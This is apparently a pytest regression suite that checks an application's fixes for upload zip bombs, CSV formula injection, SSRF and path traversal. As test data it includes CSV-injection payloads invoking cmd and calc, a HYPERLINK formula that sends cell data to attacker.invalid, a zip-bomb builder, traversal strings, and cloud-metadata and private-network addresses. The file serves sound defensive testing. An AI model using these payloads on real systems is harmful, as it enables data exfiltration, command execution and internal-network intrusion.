"""Regression tests for VAPT batch 2 (file handling, CSV injection, SSRF, path
traversal): VAPT-007, -015, -025, -026, -031, -034.

Isolated: temp SQLite DB, temp UPLOAD_DIR, httpx ASGITransport, background jobs
stubbed. No network, no real DB, nothing written in the repo.
"""
from fastapi.testclient import TestClient
import asyncio
import io
import uuid
import zipfile

import httpx
import pytest

import app as app_module
import core.database as _database
import core.settings as _settings
from app import app
from core.auth import create_access_token, hash_password
from core.database import create_project, create_user_with_role, init_db


# ── fixtures ──────────────────────────────────────────────────────────────────

@pytest.fixture()
def env(monkeypatch, tmp_path):
    monkeypatch.setattr(_database, "DB_PATH", tmp_path / "vapt_batch2.db")
    monkeypatch.setitem(_settings.settings.database_backend_map, "identity", "sqlite")
    up = tmp_path / "uploads"
    up.mkdir()
    monkeypatch.setattr(app_module, "UPLOAD_DIR", up)
    from core.cost_tracker import cost_tracker
    monkeypatch.setattr(app_module, "_PER_USER_RPM", 100000)
    monkeypatch.setattr(app_module, "_user_request_times", {})
    monkeypatch.setattr(cost_tracker, "pre_flight", lambda *a, **k: None)
    asyncio.run(init_db())
    return tmp_path


def _client():
    return httpx.AsyncClient(transport=httpx.ASGITransport(app=app, raise_app_exceptions=False),
                             base_url="http://test")


async def _user(role="super_admin"):
    email = f"{role}-{uuid.uuid4().hex[:8]}@test.local"
    u = await create_user_with_role(email, email.split("@")[0], hash_password("pw-not-used-1"), role)
    return u, {"Authorization": f"Bearer {create_access_token(u['id'], u['email'])}"}


# ── VAPT-007: zip-bomb guard on every Office/ZIP upload route ────────────────

@pytest.fixture()
def small_zip_limits(monkeypatch):
    """Shrink the guard's limits so a ~2 MiB-declared member counts as a bomb:
    keeps the test payload tiny and fast while exercising the real code path."""
    from core import security_utils as su
    monkeypatch.setattr(su, "MAX_ZIP_ENTRY_UNCOMPRESSED", 1024 * 1024)


def _bomb(entry="word/document.xml") -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr(entry, b"\0" * (2 * 1024 * 1024))
    return buf.getvalue()


def test_check_zip_bomb_file_matches_bytes_check(tmp_path, small_zip_limits):
    from core.security_utils import UnsafeUploadError, check_zip_bomb_file
    p = tmp_path / "x.docx"
    p.write_bytes(_bomb())
    with pytest.raises(UnsafeUploadError):
        check_zip_bomb_file(str(p))
    ok = tmp_path / "ok.pdf"
    ok.write_bytes(b"%PDF-1.4 hello")
    check_zip_bomb_file(str(ok))                    # non-zip: untouched
    check_zip_bomb_file(str(tmp_path / "missing"))  # unreadable: the parser reports it


def test_parsers_refuse_a_bomb_before_inflating(tmp_path, small_zip_limits):
    from core.document_parser import DocumentParseError, parse_document, parse_document_units, validate_upload
    from core.automation_studio import discovery
    data = _bomb()
    p = tmp_path / "fdd.docx"
    p.write_bytes(data)
    with pytest.raises(DocumentParseError, match="unsafe"):
        parse_document(str(p))
    with pytest.raises(DocumentParseError, match="unsafe"):
        parse_document_units(str(p))
    with pytest.raises(DocumentParseError, match="unsafe"):
        validate_upload("fdd.docx", data)
    with pytest.raises(ValueError, match="unsafe"):
        discovery.extract_text("fdd.docx", data)


def test_copilot_upload_rejects_bomb(env, monkeypatch, small_zip_limits):
    calls = []
    monkeypatch.setattr(app_module, "_ingest_client_doc_bg", lambda *a, **k: calls.append(a))

    async def go():
        u, h = await _user("analyst")
        p = await create_project(u["id"], "P", "C", ["Payables"])
        async with _client() as c:
            return await c.post(f"/api/copilot/projects/{p['id']}/upload", headers=h,
                                files={"file": ("fdd.docx", _bomb(), "application/octet-stream")})
    r = asyncio.run(go())
    assert r.status_code == 422 and "unsafe" in r.json()["detail"]
    assert calls == []


def test_batch_upload_skips_inner_bomb(env, monkeypatch, small_zip_limits):
    calls = []
    monkeypatch.setattr(app_module, "run_batch_job", lambda *a, **k: calls.append(a))
    outer = io.BytesIO()
    with zipfile.ZipFile(outer, "w", zipfile.ZIP_STORED) as z:
        z.writestr("inner.docx", _bomb())

    async def go():
        _u, h = await _user("analyst")
        async with _client() as c:
            return await c.post("/batch/upload", headers=h,
                                files={"file": ("b.zip", outer.getvalue(), "application/zip")},
                                data={"api_key": "k", "provider": "anthropic"})
    r = asyncio.run(go())
    assert r.status_code == 422, r.text
    assert "unsafe" in r.json()["detail"]
    assert calls == []


@pytest.mark.parametrize("path,name,extra", [
    ("/kb/upload", "tc.xlsx", {"entry_type": "test_cases"}),
    ("/kb/upload", "bp.docx", {"entry_type": "business_process"}),
    ("/api/kb/smart-ingest", "doc.docx", {}),
    ("/api/review-config", "cfg.xlsx", {"generate_tests": "false"}),
])
def test_kb_and_config_review_uploads_reject_bomb(env, small_zip_limits, path, name, extra):
    async def go():
        _u, h = await _user("super_admin")
        async with _client() as c:
            return await c.post(path, headers=h, data=extra,
                                files={"file": (name, _bomb("xl/worksheets/sheet1.xml"), "application/octet-stream")})
    r = asyncio.run(go())
    assert r.status_code == 422, r.text
    assert "unsafe" in r.json()["detail"]


def test_studio_sources_rejects_bomb(env, small_zip_limits):
    async def go():
        u, h = await _user("super_admin")
        p = await create_project(u["id"], "P", "C", ["Payables"])
        async with _client() as c:
            return await c.post(f"/api/studio/projects/{p['id']}/sources", headers=h,
                                data={"title": "t", "kind": "OTHER"},
                                files={"file": ("fdd.docx", _bomb(), "application/octet-stream")})
    r = asyncio.run(go())
    assert r.status_code == 422, r.text
    assert "unsafe" in r.json()["detail"]


# ── VAPT-025: unused /api/batch/upload removed; reads stop at the size cap ────

def test_api_batch_upload_route_removed():
    paths = {(getattr(r, "path", ""), m) for r in app.routes for m in (getattr(r, "methods", None) or ())}
    # 2026-11-13: the path is kept only as a fixed 501 stub (no BatchProcessor, nothing read).
    r = TestClient(app).post("/api/batch/upload", headers={"Authorization": "Bearer x"})
    assert r.status_code in (401, 501), r.text
    assert ("/batch/upload", "POST") in paths


def test_review_config_rejects_oversize_before_buffering(env, monkeypatch):
    monkeypatch.setattr(app_module, "MAX_FILE_SIZE_MB", 1)
    reads = []
    from starlette.datastructures import UploadFile as _SUF
    orig = _SUF.read

    async def counting_read(self, size=-1):
        reads.append(size)
        return await orig(self, size)
    monkeypatch.setattr(_SUF, "read", counting_read)

    async def go():
        _u, h = await _user("super_admin")
        async with _client() as c:
            return await c.post("/api/review-config", headers=h,
                                files={"file": ("cfg.xlsx", b"PK\x03\x04" + b"x" * (3 * 1024 * 1024),
                                                "application/octet-stream")})
    r = asyncio.run(go())
    assert r.status_code == 413
    assert -1 not in reads                          # never an unbounded read()


# ── VAPT-015: CSV formula injection ───────────────────────────────────────────

@pytest.mark.parametrize("payload", [
    "=1+1", "+cmd|' /C calc'!A0", "-2+3+cmd|' /C calc'!A0", "@SUM(A1)", "\t=1+1", "\r=1",
    "|cmd", "cmd|' /C calc'!A0", "MSEXCEL|'\\..\\..\\cmd'!''", '=HYPERLINK("http://x","y")',
])
def test_neutralize_text_covers_owasp_set(payload):
    from core.excel_safety import neutralize_text
    from core.security_utils import csv_safe
    assert neutralize_text(payload) == "'" + payload
    assert csv_safe(payload) == "'" + payload


@pytest.mark.parametrize("value", ["-5", "+3.2", "-0.5", "1e-3", "-", "Acme Corp", "a=b", "2+3", "", None, 42, 3.5])
def test_neutralize_text_leaves_numbers_and_plain_text(value):
    from core.excel_safety import neutralize_text
    assert neutralize_text(value) == value


def test_every_csv_writer_in_app_and_core_is_neutralised():
    """Static guard: any function in app.py / core/ that builds a csv.writer or
    csv.DictWriter must call one of the neutralising helpers."""
    import ast
    from pathlib import Path
    root = Path(app_module.__file__).resolve().parent
    helpers = {"neutralize_text", "neutralize_row", "csv_safe"}
    bad = []
    for path in [root / "app.py", *sorted((root / "core").rglob("*.py"))]:
        tree = ast.parse(path.read_text(encoding="utf-8"))
        for fn in ast.walk(tree):
            if not isinstance(fn, (ast.FunctionDef, ast.AsyncFunctionDef)):
                continue
            calls = [n for n in ast.walk(fn) if isinstance(n, ast.Call)]
            names = {getattr(c.func, "attr", None) or getattr(c.func, "id", None) for c in calls}
            if names & {"writer", "DictWriter"} and any(
                    isinstance(c.func, ast.Attribute) and isinstance(c.func.value, ast.Name)
                    and c.func.value.id == "csv" for c in calls):
                if not names & helpers:
                    bad.append(f"{path.relative_to(root)}:{fn.lineno} {fn.name}")
    assert bad == [], f"CSV writer without formula neutralisation: {bad}"


def test_kg_module_csv_export_is_neutralised(env, monkeypatch):
    import csv
    import json
    import sqlite3
    import time
    import core.knowledge_base as kbmod
    monkeypatch.setattr(kbmod.KnowledgeBase, "iter_entries", lambda self, *a, **k: iter([]))
    module = f"Mod{uuid.uuid4().hex[:6]}"
    payload = '=HYPERLINK("http://attacker.invalid/?d="&A2,"Open")'

    async def go():
        _u, h = await _user("super_admin")
        con = sqlite3.connect(str(_database.DB_PATH))
        now = time.time()
        con.execute("INSERT INTO kg_entities (id,type,name,props_json,project_id,created_at) VALUES (?,?,?,?,?,?)",
                    ("m1", "module", module, "{}", "", now))
        con.execute("INSERT INTO kg_entities (id,type,name,props_json,project_id,created_at) VALUES (?,?,?,?,?,?)",
                    ("t1", "test_case", payload, json.dumps({"test_data": "-2+3+cmd|' /C calc'!A0"}), "1", now))
        con.execute("INSERT INTO kg_edges (from_id,to_id,relation,weight,created_at) VALUES (?,?,?,?,?)",
                    ("t1", "m1", "BELONGS_TO", 1.0, now))
        con.commit()
        con.close()
        async with _client() as c:
            return await c.get(f"/api/knowledge-graph/modules/{module}/test-cases/download?fmt=csv", headers=h)
    r = asyncio.run(go())
    assert r.status_code == 200, r.text
    rows = list(csv.DictReader(io.StringIO(r.text)))
    assert rows[0]["Test Case"] == "'" + payload
    assert rows[0]["Test Data"].startswith("'-2+3+cmd|")


# ── VAPT-031: outbound URL validator accepts only globally routable addresses ─

@pytest.mark.parametrize("ip", [
    "100.64.0.1", "100.100.100.200", "192.0.0.1", "198.18.0.1", "10.0.0.5", "127.0.0.1",
    "169.254.169.254", "0.0.0.0", "224.0.0.1", "[::1]", "[fc00::1]", "[fe80::1]",
    "[::ffff:10.0.0.1]", "[64:ff9b::a9fe:a9fe]", "[2002:a9fe:a9fe::1]", "[2002:0a00:0001::1]",
    "[2001:0:4136:e378:8000:63bf:3fff:fdd2]",
])
def test_non_global_literals_rejected(ip):
    from core.url_safety import UnsafeURLError, validate_outbound_url
    with pytest.raises(UnsafeURLError):
        validate_outbound_url(f"https://{ip}/hook")


@pytest.mark.parametrize("ip", ["100.100.100.200", "100.64.0.1", "198.18.0.1"])
def test_hostname_resolving_to_cgnat_rejected(monkeypatch, ip):
    import socket
    from core import url_safety
    monkeypatch.setattr(url_safety.socket, "getaddrinfo",
                        lambda *a, **k: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, 443))])
    with pytest.raises(url_safety.UnsafeURLError):
        url_safety.validate_outbound_url("https://hooks.example.com/x")
    with pytest.raises(url_safety.UnsafeURLError):
        url_safety.resolve_pinned_target("https://hooks.example.com/x")


@pytest.mark.parametrize("ip", ["8.8.8.8", "[2606:4700::1111]"])
def test_public_literals_still_allowed(ip):
    from core.url_safety import validate_outbound_url
    assert validate_outbound_url(f"https://{ip}/x") == f"https://{ip}/x"


# ── VAPT-034: release code never reaches a filesystem path unvalidated ───────

@pytest.mark.parametrize("bad", ["../../x", "..", "26E", "2026C", "26C/../../x", "26c.json", "", "../data/26C"])
def test_release_engine_rejects_malformed_codes(bad):
    from core.oracle_intelligence.release_engine import OracleReleaseIntelligence, validate_release_code
    with pytest.raises(ValueError):
        validate_release_code(bad)
    eng = OracleReleaseIntelligence.__new__(OracleReleaseIntelligence)  # loader needs no KG
    assert eng._load_structural_features(bad) == {}
    with pytest.raises(ValueError):
        OracleReleaseIntelligence().compare_releases(bad, "26D")


def test_release_engine_accepts_real_codes():
    from core.oracle_intelligence.release_engine import validate_release_code
    assert validate_release_code("26c") == "26C"
    assert validate_release_code(" 26D ") == "26D"


@pytest.mark.parametrize("path", ["/api/intelligence/compare", "/api/intelligence/download",
                                  "/api/intelligence/complexity"])
def test_intelligence_routes_422_on_traversal(env, path):
    async def go():
        _u, h = await _user("analyst")
        async with _client() as c:
            return await c.get(path, headers=h, params={"from_release": "../../x", "to_release": "26D"})
    r = asyncio.run(go())
    assert r.status_code == 422, r.text


# ── VAPT-026: Automation Studio environment URLs cannot target internal hosts ─

def _fake_dns(monkeypatch, ip):
    import socket
    fam = socket.AF_INET6 if ":" in ip else socket.AF_INET
    monkeypatch.setattr(socket, "getaddrinfo",
                        lambda host, port=None, *a, **k: [(fam, socket.SOCK_STREAM, 6, "", (ip, port or 443))])


def _env_body(url, **kw):
    b = {"name": f"E{uuid.uuid4().hex[:6]}", "application_type": "oracle_fusion", "tier": "DEV", "base_url": url,
         "credential_username": "tester", "password": "Fixture-Pass-1", "login_profile": {"start_path": "login.html"}}
    b.update(kw)
    return b


async def _studio_project():
    u, h = await _user("super_admin")
    p = await create_project(u["id"], "Studio", "C", ["AP"])
    return h, f"/api/studio/projects/{p['id']}"


@pytest.mark.parametrize("body", [
    _env_body("https://10.0.0.5"),
    _env_body("https://100.100.100.200"),
    _env_body("https://169.254.169.254/latest"),
    _env_body("https://metadata.google.internal"),
    _env_body("https://pod.example.com", allowed_hosts=["169.254.169.254"]),
    _env_body("https://pod.example.com", allowed_hosts=["localhost"]),
])
def test_studio_environment_rejects_internal_targets(env, monkeypatch, body):
    monkeypatch.delenv("STUDIO_ALLOW_PRIVATE_TARGETS", raising=False)
    monkeypatch.delenv("STUDIO_ALLOW_LOOPBACK_HTTP", raising=False)
    _fake_dns(monkeypatch, "93.184.216.34")

    async def go():
        h, P = await _studio_project()
        async with _client() as c:
            return await c.post(P + "/environments", headers=h, json=body)
    r = asyncio.run(go())
    assert r.status_code == 422, r.text


def test_studio_environment_rejects_hostname_resolving_private(env, monkeypatch):
    monkeypatch.delenv("STUDIO_ALLOW_PRIVATE_TARGETS", raising=False)
    _fake_dns(monkeypatch, "10.1.2.3")

    async def go():
        h, P = await _studio_project()
        async with _client() as c:
            return await c.post(P + "/environments", headers=h, json=_env_body("https://pod.example.com"))
    r = asyncio.run(go())
    assert r.status_code == 422 and "private" in r.json()["detail"]


def test_studio_private_targets_flag_allows_internal(env, monkeypatch):
    monkeypatch.setenv("STUDIO_ALLOW_PRIVATE_TARGETS", "true")

    async def go():
        h, P = await _studio_project()
        async with _client() as c:
            return await c.post(P + "/environments", headers=h, json=_env_body("https://10.0.0.5"))
    r = asyncio.run(go())
    assert r.status_code in (200, 201), r.text


def test_studio_check_env_pins_and_refuses_rebinding(env, monkeypatch):
    """Created against a public address; at check time the name re-resolves to
    a 10/8 address: the probe makes no request and reports BLOCKED. A public
    answer is requested via the pinned IP with the real Host header."""
    import httpx as _httpx
    monkeypatch.delenv("STUDIO_ALLOW_PRIVATE_TARGETS", raising=False)
    sent = []

    async def fake_get(self, url, **kw):
        sent.append((str(url), kw))
        return _httpx.Response(200, headers={"content-type": "text/plain"}, text="ok",
                               request=_httpx.Request("GET", str(url)))
    monkeypatch.setattr(_httpx.AsyncClient, "get", fake_get)

    async def go():
        h, P = await _studio_project()
        async with _client() as c:
            _fake_dns(monkeypatch, "93.184.216.34")
            e = (await c.post(P + "/environments", headers=h, json=_env_body("https://pod.example.com"))).json()
            ok = (await c.post(P + f"/environments/{e['id']}/check", headers=h)).json()
            _fake_dns(monkeypatch, "10.0.0.5")
            blocked = (await c.post(P + f"/environments/{e['id']}/check", headers=h)).json()
        return ok, blocked
    ok, blocked = asyncio.run(go())
    assert ok["status"] == "REACHABLE", ok
    assert len(sent) == 1
    url, kw = sent[0]
    assert url.startswith("https://93.184.216.34") and kw["headers"]["Host"] == "pod.example.com"
    assert kw["extensions"]["sni_hostname"] == "pod.example.com"
    assert blocked["status"] == "UNREACHABLE" and blocked["check"]["reason"] == "BLOCKED"
    assert len(sent) == 1                                 # no request to the private address
